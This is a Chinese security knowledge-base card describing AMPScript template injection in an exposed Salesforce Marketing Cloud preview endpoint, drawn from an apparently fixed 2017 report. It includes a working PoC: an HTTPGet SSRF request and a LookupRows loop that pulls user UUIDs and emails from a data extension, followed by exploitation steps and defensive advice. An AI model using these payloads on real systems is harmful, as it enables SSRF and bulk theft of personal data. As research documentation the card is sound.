---
id: web-generic-ssti-ampscript-preview-message-eval-httpget-lookuprows
title: Salesforce Marketing Cloud AMPScript 求值注入：预览接口 message 参数被当 AMPScript 执行，HTTPGet 发起 SSRF、LookupRows 读 Data Extension 批量拖取用户数据
type: scenario
domain: web
path: web/generic/ssti
technique: ampscript-preview-message-eval-httpget-lookuprows-data-exfil
tags:
- web
- ssti
- ampscript
- salesforce
- marketing-cloud
- exacttarget
- ssrf
- data-leak
- expression-injection
- pii
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1373
  verified_at: '2026-12-18T18:34:48+08:00'
  notes: 已对照原文全文与 3 张截图核对：Custom HTTP Activity 表单（Business Unit、Data Extension Key driver_partners、示例 Message 为 AMPScript）、/preview 的 HTTPGet('https://ipinfo.io') 响应 org=AS22606 ExactTarget, Inc.、LookupRows+RowCount+Row+Field+V 循环输出与 1261 字节响应均与原文一致；contactKey 需从账号页 HTML 源码取 UUID 的前提、2017-11-13 报告 11-15 修复时间线与原文一致。dedup 复查：仅自身为 duplicate，20 个候选全部 new/related 0，库中无 AMPScript 同类卡。无来源 URL（riders.uber.com 为目标站点业务参考，非文章来源）、无比赛名。affected_versions 留空（原文无组件受影响版本）。未实测复现。
url: /docs/web/generic/ssti/web-generic-ssti-ampscript-preview-message-eval-httpget-lookuprows/
draft: false
kb_aliases:
- AMPScript 注入
- AMPScript 求值
- ExactTarget preview AMPScript
- Marketing Cloud 模板注入
- LookupRows 读 Data Extension
- HTTPGet AMPScript SSRF
- contactKey UUID 获取
- exacttarget-web-hook
---

## 一句话结论

ExactTarget（Salesforce Marketing Cloud）的消息预览/测试控制台暴露公网且不鉴权时，其 `/preview` 接口把请求的 `message` 参数直接交给 AMPScript 引擎求值：传 `%%=HTTPGet('https://ipinfo.io')=%%` 即借 Marketing Cloud 服务器发起任意 HTTP 请求（SSRF，响应显示 `org: AS22606 ExactTarget, Inc.`）；再用 `LookupRows('driver_partners','firstname','Shubs')` + `RowCount/Row/Field/V` 循环输出即可读取 Data Extension 数据库表，批量泄露用户 UUID、注册日期、邮箱等 PII。前提是 `contactKey` 要填一个真实账号的 UUID——可用攻击者自己账号页 HTML 源码里的 UUID。

## 原理

- **AMPScript**：Salesforce Marketing Cloud（原 ExactTarget）的脚本语言，嵌入 HTML/文本邮件、登录页、SMS 中做个性化。语法为 `%%[...]%%` 代码块、`%%=V(@x)=%%` 输出、`%%=HTTPGet('url')=%%` 等函数；服务端在渲染/预览消息时解释执行。
- **暴露的预览接口**：`GET /preview?contactKey=<uuid>&dataExtension=driver_partners&create_new=true&message=<AMPScript>&business_unit=`。页面（Custom HTTP Activity 表单：Business Unit、Endpoint、Data Extension Key、Headers JSON、Message 编辑框）是内部的“个性化消息测试工具”；界面里的示例 Message 就是 AMPScript：`%%[ SET @firstName = LOOKUP('driver_partners','firstname','partner_uuid',partner_uuid) ]%% Hi there I'm %%=v(@firstName)=%% ...`。把 message 换成任意 AMPScript 后，服务端照常求值并返回渲染结果 → 任意 AMPScript 执行。
- **contactKey 要真实 UUID**：页面提供的 Test Contact Key 是无效示例，直接用它 preview 不执行。攻击者登录自己的账号，从其 profile 页（如 `https://riders.uber.com/profile`）的 HTML 源码中取到自己的 UUID 填进 contactKey，请求才会执行。
- **HTTPGet → SSRF**：`%%=HTTPGet('https://ipinfo.io')=%%` 的响应 JSON 中 `"org":"AS22606 ExactTarget, Inc."`，证明请求由 Marketing Cloud 的服务器发出，而非攻击者；可用来打内网/云元数据/IP 白名单内部接口，或以 SaaS 出口 IP 发起请求。
- **LookupRows → Data Extension 拖数据**：Data Extension 是 Marketing Cloud 的数据库表。`LookupRows(DE名, 列, 值)` 按列值查行返回数组，`RowCount` 取行数、`Row(arr,i)` 取行、`Field(row,n)` 取第 n 列，配合 `%%=V(...)=%%` 输出。原文对 `driver_partners` 按 firstname='Shubs' 查出的每一行输出 UUID、注册日期、email、firstname；可换列值/列名枚举，或盲拖整表。
- **危害与时效**：可读公司 Data Extension 内大量用户/司机 PII 并具备 SSRF。2017-11-13 报告，11-15 修复；属于资产结构变化导致新暴露的内部工具。

## 触发条件

- Marketing Cloud 测试/预览/webhook 控制台（如 `exacttarget-web-hook.<domain>`）暴露公网且无鉴权；
- 接口接收 `message`（模板）参数并把它当 AMPScript 求值、回显渲染结果；
- 需要有效 contactKey：能用攻击者自己账号的 UUID（登录后从账号页 HTML 源码取）；
- Data Extension 名/字段名可从页面拿到（默认 dataExtension 会写在页面/请求里）或可猜。

## 利用步骤

1. 资产监控发现某域名从 Express "Not Found" 突然变成一个 “Custom HTTP Activity” 消息个性化测试表单。
2. 看表单字段：Data Extension Key 为 `driver_partners`，Message 中已有 `%%[ SET @firstName = LOOKUP(...) ]%%` 代码 → 识别为 AMPScript。
3. 页面给的 Test Contact Key（示例 UUID）不管用 → 登录自己的账号，从头像/资料页 HTML 源码中取自己的 UUID 当 contactKey。
4. 验证执行：`GET /preview?...&message=%%=HTTPGet('https://ipinfo.io')=%%` → 响应 `"org":"AS22606 ExactTarget, Inc."`（SSRF 成立）。
5. 拖数据：把 `LookupRows('driver_partners','firstname','Shubs')` 结果用 `RowCount/Row/Field` 循环 + `%%=V(...)=%%` 输出（message 参数 URL 编码），请求 /preview。
6. 响应为所有 firstname 匹配用户的 UUID/joinDate/email/firstName；换 firstname 或列名继续枚举。

## PoC

```http
GET /preview?contactKey=<your_uuid>&dataExtension=driver_partners&create_new=true&message=%25%25%3dHTTPGet(%27https%3a%2f%2fipinfo.io%27)%3d%25%25&business_unit= HTTP/1.1
Host: exacttarget-web-hook.<target>
```

响应片段：

```text
{"result":"{\r\n \"ip\": \"13.111.250.22\",\r\n \"city\": \"Indianapolis\",\r\n \"region\": \"Indiana\",\r\n \"country\": \"US\",\r\n ... \r\n \"org\": \"AS22606 ExactTarget, Inc.\",\r\n \"postal\": \"46204\"\r\n}"}
```

拖取 Data Extension 的 AMPScript（放在 `message=` 参数并 URL 编码）：

```text
%%[
SET @prefArray = LookupRows('driver_partners', 'firstname', 'Shubs')
SET @rCount = RowCount(@prefArray)
FOR @i = 1 TO @rCount DO
        SET @Row = Row(@prefArray, @i)
        SET @ID = Field(@Row, 1)
        SET @UUID = Field(@Row, 2)
        SET @joinDate = Field(@Row, 3)
        SET @email = Field(@Row, 4)
        SET @firstName = Field(@Row, 5)
]%%
        %%=V(@UUID)=%%
        %%=V(@joinDate)=%%
        %%=V(@email)=%%
        %%=V(@firstName)=%%
%%[
NEXT @i
]%%
```

## 变体与关联

- 变体：AMPScript 其他危险函数——`HTTPPost/HTTPGet2`（向内网发请求）、`Lookup/LookupOrderedRows`（读未授权 Data Extension）、`InsertDE/UpdateDE/UpsertDE`（写库）、`ContentArea/ContentBlock` 等；即使 HTTPGet 被禁用，Lookup 系列仍可拖数据。
- 关联：[[web-generic-ssti-template-delimiter-equivalent-conditional-blind]] 等通用模板注入卡（本卡是 SaaS 专属脚本语言 AMPScript 的求值注入）；SSRF 利用面见 `web/generic/ssrf` 目录。
- 关联（同源模式）：[[web-generic-ssti-jinja2-print-percent-c-globals-eval]] 等“把一个参数当模板求值”的同类。
- 边界：控制台有登录态/内网限制、禁用危险函数、contactKey 校验严格、视图无权限时失效；Data Extension 名未知时可先读页面/试常见名（如 driver_partners）。
- 变体：contactKey 可从自己账号的 HTML/JS 中取得（不一定要从 profile 页，任何渲染个人资料/前端 JS 的页面均可）。

## 检测与防御

- 防御：内部测试/预览控制台不得暴露公网，必须加认证；`message` 模板只允许受控字段，禁用 HTTPGet/HTTPPost、Lookup/InsertDE 等危险函数或做白名单（Marketing Cloud 支持按账号禁用函数的权限配置）。
- 检测：对 `/preview` 类接口的异常 `message`（`%%[`、`HTTPGet`、`LookupRows`）、来自营销云出口 IP 的异常出站请求、异常 Data Extension 读取告警。
- 资产侧：持续监控子域名/资产变化（本漏洞正是“资产结构变更”暴露出的新攻击面）。
